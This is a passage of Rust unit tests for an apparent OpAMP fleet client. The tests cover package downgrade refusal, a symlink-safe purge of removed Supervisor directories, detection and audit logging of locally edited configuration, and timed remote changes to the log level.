                            version: version.to_string(),
                            file: Some(hivevm_opamp::proto::DownloadableFile {
                                download_url: "/x".to_string(),
                                content_hash: b"chash".to_vec(),
                                ..Default::default()
                            }),
                            hash: version.as_bytes().to_vec(),
                            ..Default::default()
                        },
                    )]
                    .into(),
                    all_packages_hash: version.as_bytes().to_vec(),
                }),
                ..Default::default()
            });
            let statuses = agent.next_report().package_statuses.expect("statuses");
            (handled.package_download.is_some(), statuses.error_message)
        };

        let mut a = supervisor("a");
        assert!(offer(&mut a, "0.110.0").0);
        a.package_applied(b"0.110.0".to_vec(), Ok("0.110.0".to_string()));
        drop(a);
        purge_removed(&config, &["a".to_string()]);
        assert!(!config.supervisor_dir("a").exists(), "a is purged");
        assert!(
            state.join(HIGH_WATER_FILE).is_file(),
            "the purge leaves the mark file"
        );

        for name in ["b", "a"] {
            let mut readded = supervisor(name);
            let (downloads, why) = offer(&mut readded, "0.109.0");
            assert!(!downloads, "{name}: nothing below the mark is fetched");
            assert!(
                why.contains("0.110.0"),
                "{name}: the refusal names the mark: {why}"
            );
            assert!(
                offer(&mut readded, "0.110.0+other").0,
                "{name}: equal is taken"
            );
            assert!(offer(&mut readded, "0.111.0").0, "{name}: newer is taken");
            drop(readded);
            purge_removed(&config, &[name.to_string()]);
        }
    }

    /// CLT-supervisor-set-and-log-level hardening: the purge never recurses through a symlink
    /// planted where a Supervisor's directory should be — it removes the link, not what it points
    /// at. A `name` cannot itself traverse (CLT-supervisor-set-and-log-level), so this is the only
    /// way the delete could have escaped, and it does not.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[cfg(unix)]
    #[test]
    fn the_purge_does_not_follow_a_symlink_out_of_the_supervisors_root() {
        let dir = tempfile::tempdir().expect("tempdir");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            dir.path().join("supervisors").to_string_lossy()
        ))
        .expect("config");

        // A precious directory outside the supervisors root, with a file the purge must not touch.
        let outside = dir.path().join("precious");
        std::fs::create_dir_all(&outside).expect("create");
        std::fs::write(outside.join("keep"), "important").expect("write");

        // A Supervisor directory that is really a symlink pointing at it.
        std::fs::create_dir_all(config.supervisors_root()).expect("root");
        let link = config.supervisor_dir("evil");
        std::os::unix::fs::symlink(&outside, &link).expect("symlink");

        purge_removed(&config, &["evil".to_string()]);

        assert!(
            outside.join("keep").is_file(),
            "the symlink target and its contents survive"
        );
        assert!(!link.exists(), "the stray symlink itself is removed");
    }

    /// An offer whose entries carry no blocks empties the set: the file keeps its globals and
    /// loses its `[[supervisor]]` blocks.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn an_empty_offer_removes_every_block() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        std::fs::write(
            &path,
            "endpoint = \"wss://fleet.example:4320/v1/opamp\"\n\n\
             [[supervisor]]\ntype = \"command\"\nname = \"old\"\ncommand = \"old\"\n",
        )
        .expect("write");
        let (blocks, tables) = offered_blocks(&offer_of(&[("fleet", "")])).expect("parse");
        assert!(blocks.is_empty());
        let text = write_supervisors(&path, tables).expect("rewrite");
        assert!(!text.contains("supervisor"), "{}", *text);
        assert!(text.contains("endpoint"), "{}", *text);
    }

    /// A Client whose file carries `blocks` and whose own Agent stored `stored` as the set it
    /// applied last, with the hash `hash`.
    fn stored_and_edited(dir: &Path, blocks: &str, stored: &str) -> ClientConfig {
        use crate::supervisor::ports::AgentStorage as _;
        let path = dir.join("supervisor.toml");
        std::fs::write(
            &path,
            format!(
                "endpoint = \"ws://127.0.0.1:1/v1/opamp\"\nstate_dir = {state:?}\n\n{blocks}",
                state = dir.join("state").to_string_lossy(),
            ),
        )
        .expect("write");
        let config = ClientConfig::load(&path).expect("load");
        crate::platform::storage::Storage::new(config.state_dir.clone())
            .expect("storage")
            .store_remote_config(&offer_of(&[("fleet", stored)]))
            .expect("store");
        config
    }

    const EDITED: &str =
        "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"edited\"\n";

    /// At start, a block edited on the host, one added and one gone are each named in a warning.
    /// The stored hash is reported neither as applied nor in any status, and the stored set and
    /// its entry files stay (CLT-supervisor-set-and-log-level §16 to §18).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn a_locally_edited_block_is_logged_and_the_stored_hash_is_not_reported() {
        let dir = tempfile::tempdir().expect("tempdir");
        let extra = "[[supervisor]]\ntype = \"command\"\nname = \"extra\"\ncommand = \"agent\"\n";
        let old = "[[supervisor]]\ntype = \"command\"\nname = \"old\"\ncommand = \"agent\"\n";
        let config = stored_and_edited(
            dir.path(),
            &format!("{EDITED}{extra}"),
            &format!("{AGENT}{old}"),
        );
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();

        let (engine, logs) = crate::test_support::capture_logs(|| {
            crate::supervisor::build_engine(
                &config,
                &shutdown,
                crate::supervisor::process::Spawner::Local,
            )
        });
        let mut engine = engine.expect("build");

        assert!(
            logs.contains("WARN")
                && logs.contains(r#"changed=["agent"]"#)
                && logs.contains(r#"added=["extra"]"#)
                && logs.contains(r#"gone=["old"]"#),
            "{logs}"
        );
        let reports = engine.poll_reports();
        assert!(
            reports[0].remote_config_status.is_none(),
            "{:?}",
            reports[0].remote_config_status
        );
        assert_eq!(reports.len(), 3, "the file's two blocks run");
        assert!(config.state_dir.join("remote-config.pb").is_file());
        assert!(config.state_dir.join("config").join("fleet").is_file());
    }

    /// A Supervisor set found edited at start is on the audit record, naming the changed block and
    /// the stored hash.
    /// Verifies: SEC-audit-records-chained
    #[tokio::test]
    async fn a_drift_at_start_is_on_the_audit_record() {
        let dir = tempfile::tempdir().expect("tempdir");
        let config = stored_and_edited(dir.path(), EDITED, AGENT);
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();

        crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");

        let entries = crate::observability::audit::entries(&config.state_dir);
        let edited = entries
            .iter()
            .find(|entry| entry["event"] == "supervisor_set.edited")
            .unwrap_or_else(|| panic!("no drift on the record: {entries:#?}"));
        assert_eq!(edited["changed"], "agent");
        assert_eq!(edited["hash"], hex::encode(b"hash"));
    }

    /// An offered Supervisor set the Client refuses is on the audit record, with its hash and the
    /// reason.
    /// Verifies: SEC-audit-records-chained, Q-9
    #[tokio::test]
    async fn a_refused_configuration_is_on_the_audit_record() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut config = stored_and_edited(dir.path(), AGENT, AGENT);
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");

        let broken = offer_of(&[("fleet", "[[supervisor]\n")]);
        apply(&mut engine, &mut config, broken, &shutdown, &no_level()).await;

        let entries = crate::observability::audit::entries(&config.state_dir);
        let refused = entries
            .iter()
            .find(|entry| entry["event"] == "remote_config.refused")
            .unwrap_or_else(|| panic!("no refusal on the record: {entries:#?}"));
        assert_eq!(refused["hash"], hex::encode(b"hash"));
        assert!(
            refused["reason"].as_str().is_some_and(|r| !r.is_empty()),
            "{refused}"
        );
    }

    /// A comment, other spelling and another order of the same blocks are no difference: the
    /// stored hash is restored as applied and nothing is logged about the set
    /// (CLT-supervisor-set-and-log-level §16 and §20).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn a_comment_or_a_reformatted_file_is_no_difference() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        let dir = tempfile::tempdir().expect("tempdir");
        let other = "[[supervisor]]\ntype = \"command\"\nname = \"other\"\ncommand = \"agent\"\n";
        let reformatted = "# the other one first, edited by hand\n\
                           [[supervisor]]\nname = 'other'\ncommand = \"agent\"   # same\n\
                           type = \"command\"\n\n\
                           [[supervisor]]\ncommand='agent'\nname='agent'\ntype='command'\n";
        let config = stored_and_edited(dir.path(), reformatted, &format!("{AGENT}{other}"));
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();

        let (engine, logs) = crate::test_support::capture_logs(|| {
            crate::supervisor::build_engine(
                &config,
                &shutdown,
                crate::supervisor::process::Spawner::Local,
            )
        });
        let mut engine = engine.expect("build");

        assert!(!logs.contains("differ"), "{logs}");
        let status = engine.poll_reports()[0]
            .remote_config_status
            .clone()
            .expect("restored");
        assert_eq!(status.last_remote_config_hash, b"hash");
        assert_eq!(status.status, RemoteConfigStatuses::Applied as i32);
    }

    /// After a difference at start, the Server's offer of the stored hash is an apply, not a
    /// report: it reaches the Supervisor-set apply, which rewrites the edited block
    /// (CLT-supervisor-set-and-log-level §19).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn the_servers_offer_of_the_stored_hash_is_applied_after_a_difference() {
        use hivevm_opamp::proto::{RemoteConfigStatuses, ServerToAgent};
        let dir = tempfile::tempdir().expect("tempdir");
        let mut config = stored_and_edited(dir.path(), EDITED, AGENT);
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");
        let uid = engine.poll_reports()[0].instance_uid.clone();

        engine.handle(&ServerToAgent {
            instance_uid: uid,
            remote_config: Some(offer_of(&[("fleet", AGENT)])),
            ..Default::default()
        });
        let offer = engine
            .take_self_config()
            .expect("the stored hash is applied, not reported");
        apply(&mut engine, &mut config, offer, &shutdown, &no_level()).await;

        let status = engine.poll_reports()[0]
            .remote_config_status
            .clone()
            .expect("a status");
        assert_eq!(status.last_remote_config_hash, b"hash");
        assert_eq!(status.status, RemoteConfigStatuses::Applied as i32);
        let text = std::fs::read_to_string(config.path.as_ref().expect("path")).expect("read");
        assert!(
            text.contains("command = \"agent\"") && !text.contains("edited"),
            "{text}"
        );
    }

    /// A level that changes no filter, for an apply whose offer carries none.
    fn no_level() -> RemoteLevel {
        RemoteLevel::new(|_| Ok(()), "info".to_string())
    }

    /// A level whose filter records each change, and the record.
    fn recording_level() -> (RemoteLevel, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
        let record = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let changes = std::sync::Arc::clone(&record);
        let level = RemoteLevel::new(
            move |directives| {
                changes.lock().expect("record").push(directives.to_string());
                Ok(())
            },
            "info".to_string(),
        );
        (level, record)
    }

    /// Lines a test's own subscriber wrote.
    #[derive(Clone, Default)]
    struct Lines(std::sync::Arc<std::sync::Mutex<Vec<u8>>>);

    impl std::io::Write for Lines {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.0.lock().expect("lines").extend_from_slice(bytes);
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    impl Lines {
        fn text(&self) -> String {
            String::from_utf8(self.0.lock().expect("lines").clone()).expect("utf-8")
        }
    }

    /// A subscriber for this thread whose filter reloads as the one `main` installs, starting at
    /// `info`, with the level over it and the lines it lets through.
    fn reloadable_filter() -> (RemoteLevel, tracing::subscriber::DefaultGuard, Lines) {
        use tracing_subscriber::layer::SubscriberExt as _;
        let (filter, handle) =
            tracing_subscriber::reload::Layer::new(tracing_subscriber::EnvFilter::new("info"));
        let lines = Lines::default();
        let writer = lines.clone();
        let subscriber = tracing_subscriber::registry().with(filter).with(
            tracing_subscriber::fmt::layer()
                .with_ansi(false)
                .with_writer(move || writer.clone()),
        );
        let guard = tracing::subscriber::set_default(subscriber);
        let level = RemoteLevel::new(
            move |directives| {
                handle
                    .reload(tracing_subscriber::EnvFilter::new(directives))
                    .map_err(|e| e.to_string())
            },
            "info".to_string(),
        );
        (level, guard, lines)
    }

    /// The status the Client's own Agent reports next.
    fn self_status(engine: &mut Engine) -> hivevm_opamp::proto::RemoteConfigStatus {
        engine.poll_reports()[0]
            .remote_config_status
            .clone()
            .expect("a status")
    }

    const DEBUG: &str = "[logging]\nlevel = \"debug\"\n";

    /// An offered `debug` lets `debug` lines through for `remote_level_secs`, then the start level
    /// returns by itself. Each change is logged at `info` with the level and the time left, and a
    /// later offer without a level ends a raise at once (CLT-supervisor-set-and-log-level §36 to
    /// §38).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test(start_paused = true)]
    async fn an_offered_level_is_applied_and_falls_back_after_its_time() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        use std::time::Duration;
        let (level, _guard, lines) = reloadable_filter();
        let dir = tempfile::tempdir().expect("tempdir");
        let mut config = stored_and_edited(dir.path(), AGENT, AGENT);
        config.logging.remote_level_secs = 60;
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");
        let raising = offer_of(&[("fleet", AGENT), ("logging", DEBUG)]);

        tracing::debug!("probe before the offer");
        apply(&mut engine, &mut config, raising.clone(), &shutdown, &level).await;
        assert_eq!(
            self_status(&mut engine).status,
            RemoteConfigStatuses::Applied as i32
        );
        tracing::debug!("probe while raised");
        tokio::time::sleep(Duration::from_secs(59)).await;
        tracing::debug!("probe a second before the end");
        tokio::time::sleep(Duration::from_secs(2)).await;
        tracing::debug!("probe after the time");

        let text = lines.text();
        assert!(!text.contains("probe before the offer"), "{text}");
        assert!(text.contains("probe while raised"), "{text}");
        assert!(text.contains("probe a second before the end"), "{text}");
        assert!(!text.contains("probe after the time"), "{text}");
        assert!(
            text.contains("level=\"debug\"") && text.contains("secs_left=60"),
            "{text}"
        );
        assert!(
            text.contains("the time of the raised level ran out"),
            "{text}"
        );

        apply(&mut engine, &mut config, raising, &shutdown, &level).await;
        apply(
            &mut engine,
            &mut config,
            offer_of(&[("fleet", AGENT)]),
            &shutdown,
            &level,
        )
        .await;
        tracing::debug!("probe after an offer without a level");
        let text = lines.text();
        assert!(
            !text.contains("probe after an offer without a level"),
            "{text}"
        );
        assert!(
            text.contains("the last applied offer carries no level"),
            "{text}"
        );
    }

    /// An unknown level, one in another spelling, and a level in two entries each fail the offer
    /// with the reason before anything stops: the Supervisor runs on, the file stays, and the
    /// filter is untouched (CLT-supervisor-set-and-log-level §36).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn an_unknown_level_fails_the_offer_before_anything_stops() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        for (entries, reason) in [
            (
                vec![("fleet", "[logging]\nlevel = \"loud\"\n")],
                "not one of",
            ),
            (
                vec![("fleet", "[logging]\nlevel = \"DEBUG\"\n")],
                "not one of",
            ),
            (vec![("fleet", "[logging]\nlevel = 4\n")], "not one of"),
            (vec![("a", DEBUG), ("b", DEBUG)], "both carry"),
        ] {
            let dir = tempfile::tempdir().expect("tempdir");
            let mut config = stored_and_edited(dir.path(), AGENT, AGENT);
            let path = config.path.clone().expect("path");
            let before = std::fs::read(&path).expect("read");
            let (_tx, shutdown) = crate::shutdown::shutdown_channel();
            let mut engine = crate::supervisor::build_engine(
                &config,
                &shutdown,
                crate::supervisor::process::Spawner::Local,
            )
            .expect("build");
            let _ = engine.poll_reports();
            let (level, record) = recording_level();

            // The offer carries no block, so it would remove the running Supervisor.
            apply(
                &mut engine,
                &mut config,
                offer_of(&entries),
                &shutdown,
                &level,
            )
            .await;

            let reports = engine.poll_reports();
            let status = reports[0].remote_config_status.clone().expect("a status");
            assert_eq!(
                status.status,
                RemoteConfigStatuses::Failed as i32,
                "{entries:?}"
            );
            assert!(status.error_message.contains(reason), "{status:?}");
            assert_eq!(config.supervisors.len(), 1, "{entries:?}");
            assert_eq!(std::fs::read(&path).expect("read"), before, "{entries:?}");
            assert!(record.lock().expect("record").is_empty(), "{entries:?}");
        }
    }

    /// A stored offer with a level, read at start, raises nothing: it still holds, and no change
    /// of the level is logged (CLT-supervisor-set-and-log-level §39).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn a_stored_offer_raises_no_level_at_start() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        let dir = tempfile::tempdir().expect("tempdir");
        let config = stored_and_edited(dir.path(), AGENT, &format!("{AGENT}{DEBUG}"));
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();

        let (engine, logs) = crate::test_support::capture_logs(|| {
            crate::supervisor::build_engine(
                &config,
                &shutdown,
                crate::supervisor::process::Spawner::Local,
            )
        });
        let mut engine = engine.expect("build");

        assert!(!logs.contains("log level"), "{logs}");
        let status = self_status(&mut engine);
        assert_eq!(status.status, RemoteConfigStatuses::Applied as i32);
        assert_eq!(status.last_remote_config_hash, b"hash");
    }

    /// An applied level, and the other keys of `[logging]` beside it, leave `supervisor.toml` byte
    /// for byte as it was (CLT-supervisor-set-and-log-level §40).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn an_applied_level_leaves_the_file_unchanged() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        let dir = tempfile::tempdir().expect("tempdir");
        let mut config = stored_and_edited(dir.path(), AGENT, AGENT);
        let path = config.path.clone().expect("path");
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");
        // The file as a set apply writes these blocks, so that only the level could differ.
        let plain = offer_of(&[("fleet", AGENT)]);
        apply(&mut engine, &mut config, plain, &shutdown, &no_level()).await;
        let before = std::fs::read(&path).expect("read");
        let (level, record) = recording_level();
        let offer = offer_of(&[(
            "fleet",
            &format!("{AGENT}\n{DEBUG}remote_level_secs = 1\nkeep = 1\n"),
        )]);

        apply(&mut engine, &mut config, offer, &shutdown, &level).await;

        assert_eq!(
            self_status(&mut engine).status,
            RemoteConfigStatuses::Applied as i32
        );
        assert_eq!(*record.lock().expect("record"), ["debug"]);
        assert_eq!(std::fs::read(&path).expect("read"), before);
        assert_eq!(config.logging.remote_level_secs, 3600);
    }
}
